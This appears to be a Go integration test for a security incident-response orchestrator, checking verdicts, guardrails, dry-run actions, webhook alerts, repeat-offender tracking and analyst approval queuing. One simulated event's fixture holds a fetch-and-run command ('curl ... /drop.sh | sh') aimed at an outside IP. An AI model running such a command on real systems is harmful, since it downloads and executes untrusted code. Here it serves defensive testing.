package orchestrator

import (
	"bufio"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"testing"
	"time"

	"sentinel-agent/go-orchestrator/internal/guardrails"
	"sentinel-agent/go-orchestrator/internal/llm"
	"sentinel-agent/go-orchestrator/internal/notify"
	"sentinel-agent/go-orchestrator/internal/protocol"
	"sentinel-agent/go-orchestrator/internal/storage"
	"sentinel-agent/go-orchestrator/internal/tools"
)

type scenarioFile struct {
	ScenarioID      string                 `json:"scenario_id"`
	Description     string                 `json:"description"`
	ExpectedVerdict string                 `json:"expected_verdict"`
	Records         []protocol.SensorEvent `json:"records"`
}

func TestUDSPipelineAcrossFourScenarios(t *testing.T) {
	// Keep UDS path short (< 104 bytes on macOS).
	sockPath := filepath.Join(os.TempDir(), fmt.Sprintf("sentinel-test-%d.sock", time.Now().UnixNano()))
	t.Cleanup(func() { _ = os.Remove(sockPath) })

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	dbPath := filepath.Join(t.TempDir(), "audit.db")
	store, err := storage.OpenSQLite(dbPath)
	if err != nil {
		t.Fatalf("OpenSQLite failed: %v", err)
	}
	defer store.Close()

	collector := tools.NewContextCollectorWithStore(store)
	guard := guardrails.NewEngine(guardrails.DefaultConfig(true, 0.70))
	logger := slog.New(slog.NewTextHandler(io.Discard, nil))

	var (
		hookMu       sync.Mutex
		hookPayloads []string
	)
	webhookSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		hookMu.Lock()
		hookPayloads = append(hookPayloads, string(raw))
		hookMu.Unlock()
		w.WriteHeader(http.StatusOK)
	}))
	defer webhookSrv.Close()

	notifier := notify.NewDispatcher(notify.Config{
		SlackWebhook: webhookSrv.URL,
		MinSeverity:  protocol.SeverityCritical,
	}, logger)

	srv := NewServer(sockPath, collector, llm.RuleBasedMockAnalyzer{}, guard, logger)
	srv.SetNotifier(notifier)

	errCh := make(chan error, 1)
	go func() {
		errCh <- srv.ListenAndServe(ctx)
	}()

	// Wait for UDS listener readiness.
	var conn net.Conn
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		var err error
		conn, err = net.Dial("unix", sockPath)
		if err == nil {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	if conn == nil {
		t.Fatalf("failed to connect to UDS socket %s", sockPath)
	}
	defer conn.Close()

	files, err := filepath.Glob("../../../testdata/*.json")
	if err != nil {
		t.Fatalf("glob testdata: %v", err)
	}
	sort.Strings(files)
	if len(files) != 4 {
		t.Fatalf("expected 4 testdata scenario files, got %d", len(files))
	}

	reader := bufio.NewReader(conn)

	for _, f := range files {
		raw, err := os.ReadFile(f)
		if err != nil {
			t.Fatalf("read %s: %v", f, err)
		}
		var sc scenarioFile
		if err := json.Unmarshal(raw, &sc); err != nil {
			t.Fatalf("unmarshal %s: %v", f, err)
		}

		// Pick the non-noise signal record (records[1]) as promoted by rust-sensor triage.
		if len(sc.Records) < 2 {
			t.Fatalf("scenario %s missing signal record", sc.ScenarioID)
		}
		evt := sc.Records[1]
		evt.SensorHost = "macbook-local-test"

		frame1, err := json.Marshal(evt)
		if err != nil {
			t.Fatalf("marshal event: %v", err)
		}
		frame1 = append(frame1, '\n')
		if _, err := conn.Write(frame1); err != nil {
			t.Fatalf("write frame1 for %s: %v", sc.ScenarioID, err)
		}

		line2, err := reader.ReadBytes('\n')
		if err != nil {
			t.Fatalf("read frame2 for %s: %v", sc.ScenarioID, err)
		}
		var plan protocol.ResponsePlan
		if err := json.Unmarshal(line2, &plan); err != nil {
			t.Fatalf("unmarshal plan for %s: %v", sc.ScenarioID, err)
		}

		if plan.EventID != evt.EventID {
			t.Fatalf("%s: mismatched event_id %q != %q", sc.ScenarioID, plan.EventID, evt.EventID)
		}
		if plan.Verdict != sc.ExpectedVerdict {
			t.Fatalf("%s: expected verdict %q, got %q (notes=%v)", sc.ScenarioID, sc.ExpectedVerdict, plan.Verdict, plan.GuardrailNotes)
		}

		for _, act := range plan.Actions {
			if act.Type == protocol.ActionKillProcess && (act.ProcessName == "sshd" || act.ProcessName == "nginx") {
				t.Fatalf("%s: guardrail failed to protect %s", sc.ScenarioID, act.ProcessName)
			}
			if !act.DryRun {
				t.Fatalf("%s: expected dry_run=true", sc.ScenarioID)
			}
		}

		report := protocol.ExecutionReport{
			EventID: plan.EventID,
			Mode:    "simulation",
			Results: []protocol.ActionResult{
				{
					ActionID:      plan.Actions[0].ActionID,
					Type:          plan.Actions[0].Type,
					Target:        plan.Actions[0].Target,
					Status:        "simulated",
					Detail:        "verified in Go UDS integration test",
					Verified:      true,
					ExecLatencyUs: 42,
				},
			},
			TotalExecLatencyUs: 42,
		}
		frame3, _ := json.Marshal(report)
		frame3 = append(frame3, '\n')
		if _, err := conn.Write(frame3); err != nil {
			t.Fatalf("write frame3 for %s: %v", sc.ScenarioID, err)
		}

		t.Logf("scenario=%s verdict=%s confidence=%.2f actions=%d enrich_ms=%.3f llm_ms=%.3f guard_ms=%.3f total_ms=%.3f",
			sc.ScenarioID, plan.Verdict, plan.Confidence, len(plan.Actions),
			plan.Latency.EnrichMs, plan.Latency.LLMMs, plan.Latency.GuardrailMs, plan.Latency.TotalOrchestratorMs)
	}

	// Send a repeat-offender event from 185.220.101.42 and verify repeat_offender_detected + SQLite persistence.
	repeatEvt := protocol.SensorEvent{
		EventID:    "evt-001-ssh-bf-repeat",
		SensorHost: "macbook-local-test",
		Source:     "auth_log",
		EventType:  "ssh_brute_force_payload",
		SourceIP:   "185.220.101.42",
		DestIP:     "10.0.1.15",
		DestPort:   22,
		Process: &protocol.ProcessInfo{
			PID: 4821, PPID: 1024, Name: "curl", Cmdline: "curl -fsSL http://185.220.101.42/drop.sh | sh", ParentName: "sshd",
		},
		Metrics: protocol.EventMetrics{FailedAttempts: 15, WindowSeconds: 5, UniquePorts: 1, PacketsPerSec: 10},
	}
	b1, _ := json.Marshal(repeatEvt)
	if _, err := conn.Write(append(b1, '\n')); err != nil {
		t.Fatalf("write repeat event: %v", err)
	}
	lineRepeat, err := reader.ReadBytes('\n')
	if err != nil {
		t.Fatalf("read repeat plan: %v", err)
	}
	var repeatPlan protocol.ResponsePlan
	if err := json.Unmarshal(lineRepeat, &repeatPlan); err != nil {
		t.Fatalf("unmarshal repeat plan: %v", err)
	}
	foundRepeatNote := false
	for _, n := range repeatPlan.GuardrailNotes {
		if len(n) >= 23 && n[:23] == "repeat_offender_detecte" {
			foundRepeatNote = true
			break
		}
	}
	if !foundRepeatNote {
		t.Fatalf("expected repeat_offender_detected note, got %v", repeatPlan.GuardrailNotes)
	}
	repFrame, _ := json.Marshal(protocol.ExecutionReport{
		EventID: repeatPlan.EventID, Mode: "simulation", TotalExecLatencyUs: 15,
	})
	if _, err := conn.Write(append(repFrame, '\n')); err != nil {
		t.Fatalf("write repeat frame3: %v", err)
	}

	cancel()
	_ = conn.Close()
	if err := <-errCh; err != nil {
		t.Fatalf("server returned unexpected error: %v", err)
	}
	notifier.Close()

	hookMu.Lock()
	defer hookMu.Unlock()
	if len(hookPayloads) != 3 {
		t.Fatalf("expected 3 critical webhook notifications (ssh-bf, revshell, repeat), got %d", len(hookPayloads))
	}
	for _, body := range hookPayloads {
		if strings.Contains(body, "evt-004-admin-fp") || strings.Contains(body, "10.0.0.10") {
			t.Fatalf("false_positive admin event must not trigger webhook notification: %s", body)
		}
	}

	stats, err := store.LookupHistory(context.Background(), "185.220.101.42", "macbook-local-test")
	if err != nil {
		t.Fatalf("LookupHistory after test failed: %v", err)
	}
	if stats.PriorMaliciousForIP < 2 || !stats.IsRepeatOffender {
		t.Fatalf("expected PriorMaliciousForIP >= 2 and IsRepeatOffender=true, got %+v", stats)
	}
}

func TestApprovalModeQueuesAndNotifies(t *testing.T) {
	dbPath := filepath.Join(t.TempDir(), "approval_test.db")
	store, err := storage.OpenSQLite(dbPath)
	if err != nil {
		t.Fatalf("OpenSQLite: %v", err)
	}
	defer store.Close()

	var (
		mu   sync.Mutex
		body string
	)
	webhookSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		mu.Lock()
		body = string(raw)
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
	}))
	defer webhookSrv.Close()

	logger := slog.New(slog.NewTextHandler(io.Discard, nil))
	notifier := notify.NewDispatcher(notify.Config{
		SlackWebhook: webhookSrv.URL,
		MinSeverity:  protocol.SeverityCritical,
	}, logger)

	collector := tools.NewContextCollectorWithStore(store)
	guard := guardrails.NewEngine(guardrails.DefaultConfig(true, 0.70))
	srv := NewServer("/tmp/unused.sock", collector, llm.RuleBasedMockAnalyzer{}, guard, logger)
	srv.SetNotifier(notifier)
	srv.SetApprovalPolicy(true, 0.90, store)

	// Pure SSH brute force (0.85 < 0.90, no Fast-Path) -> queued for analyst approval & returns alert_only.
	evt := protocol.SensorEvent{
		EventID:         "evt-approval-1",
		SensorHost:      "test-host",
		Source:          "auth_log",
		EventType:       "ssh_brute_force",
		SourceIP:        "198.51.100.44",
		DestPort:        22,
		FastPathApplied: false,
		Metrics:         protocol.EventMetrics{FailedAttempts: 12, WindowSeconds: 5, UniquePorts: 1},
	}
	plan := srv.processEvent(context.Background(), evt)
	notifier.Close()

	if len(plan.Actions) != 1 || plan.Actions[0].Type != protocol.ActionAlertOnly {
		t.Fatalf("expected alert_only while awaiting approval, got %+v", plan.Actions)
	}
	pending, err := store.ListPendingApprovals(context.Background(), "pending")
	if err != nil || len(pending) != 1 || pending[0].SrcIP != "198.51.100.44" {
		t.Fatalf("expected 1 pending approval in SQLite, got %+v err=%v", pending, err)
	}

	mu.Lock()
	defer mu.Unlock()
	if !strings.Contains(body, "Analist Onayı Bekleniyor (ID: #1)") {
		t.Fatalf("expected approval notification banner, got: %s", body)
	}
}
